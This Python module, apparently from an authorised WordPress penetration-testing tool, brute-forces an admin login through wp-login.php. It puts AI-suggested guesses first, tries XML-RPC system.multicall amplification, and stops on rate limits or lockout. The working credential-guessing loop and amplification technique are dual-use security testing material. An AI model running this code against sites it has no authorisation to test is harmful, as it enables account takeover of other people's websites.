"""Capped, authorised-only password brute-force against the identified admin.

Primary method is the normal login form (one request per attempt, success detected
by the ``wordpress_logged_in`` cookie). It is lockout-aware: on a 429 or a lockout
message it stops immediately so it never locks out the account it is testing.

Ethics: only ever run against a target you own or are authorised to test. The
built-in list is tiny (a demo, not a real cracking run); extend it with --passwords.
"""

from __future__ import annotations

import time
from importlib import resources

from .http_client import HttpError, WpHttp
from .models import BruteforceResult, Report

_LOCKOUT = ("too many failed login", "locked out")


def load_common_passwords() -> list[str]:
    try:
        text = resources.files("wp_enum_agent.data").joinpath("common_passwords.txt").read_text()
    except (FileNotFoundError, ModuleNotFoundError):
        return ["admin", "password", "123456"]
    out = []
    for line in text.splitlines():
        line = line.strip()
        if line and not line.startswith("#") and line not in out:
            out.append(line)
    return out


# Cap the AI-suggested contribution so targeted guesses are tried first but can never
# crowd the curated common list (which holds the known-weak defaults) out of the budget.
MAX_SUGGESTED = 15


def build_password_list(extra: list[str], suggested: list[str], cap: int) -> list[str]:
    """Order: AI-suggested (targeted) first, then user extras, then the common list."""
    ordered: list[str] = []
    for group in (suggested[:MAX_SUGGESTED], extra, load_common_passwords()):
        for pw in group:
            if pw and pw not in ordered:
                ordered.append(pw)
    return ordered[:cap]


def _login_succeeded(http: WpHttp) -> bool:
    return any(c.name.startswith("wordpress_logged_in") for c in http.session.cookies)


def _clear_login_cookies(http: WpHttp) -> None:
    """Drop any pre-existing auth cookie so success detection is never a stale hit."""
    jar = http.session.cookies
    for c in list(jar):
        if c.name.startswith("wordpress_logged_in"):
            jar.clear(c.domain, c.path, c.name)


def bruteforce_login(
    http: WpHttp,
    report: Report,
    username: str,
    passwords: list[str],
    *,
    delay: float = 0.3,
) -> BruteforceResult:
    result = BruteforceResult(attempted=True, username=username)
    _clear_login_cookies(http)
    http.prime_login_cookie()

    # Opportunistic XML-RPC amplification: if system.multicall is available, the whole
    # candidate list can be tested in a single HTTP request. Modern WordPress aborts the
    # multicall after the first failed auth, so this only succeeds when a correct password
    # is tried before any wrong one — but when it works it is dramatically faster, and it
    # exercises the classic amplification vector. The form login below is the reliable path.
    if report.xmlrpc_multicall:
        from .techniques.xmlrpc import multicall_login

        try:
            found_pw, attempts = multicall_login(http, username, passwords)
            if found_pw:
                result.attempts += attempts
                result.found = True
                result.password = found_pw
                report.note(
                    f"bruteforce: valid credentials found for '{username}' via "
                    "xmlrpc system.multicall (single-request amplification)"
                )
                return result
            report.note(
                "bruteforce: xmlrpc multicall did not crack it (modern WordPress aborts "
                "a multicall after the first wrong password); falling back to form login"
            )
        except HttpError as exc:
            report.note(f"bruteforce: xmlrpc multicall failed ({exc}); using form login")

    for i, pw in enumerate(passwords):
        result.attempts += 1
        try:
            resp = http.post(
                "wp-login.php",
                data={
                    "log": username,
                    "pwd": pw,
                    "wp-submit": "Log In",
                    "testcookie": "1",
                    "redirect_to": "",
                },
            )
        except HttpError as exc:
            report.note(f"bruteforce: request failed: {exc}")
            result.stopped_reason = "network error"
            break

        if _login_succeeded(http):
            result.found = True
            result.password = pw
            report.note(f"bruteforce: valid credentials found for '{username}'")
            break

        if resp.status_code == 429:
            result.stopped_reason = "rate-limited (429)"
            report.note("bruteforce: rate-limited — stopping to avoid lockout")
            break
        if any(s in (resp.text or "").lower() for s in _LOCKOUT):
            result.stopped_reason = "lockout detected"
            report.note("bruteforce: lockout detected — stopping")
            break
        if delay and i < len(passwords) - 1:
            time.sleep(delay)

    if not result.found and not result.stopped_reason:
        report.note(
            f"bruteforce: no weak password found for '{username}' in {result.attempts} tries"
        )
    return result
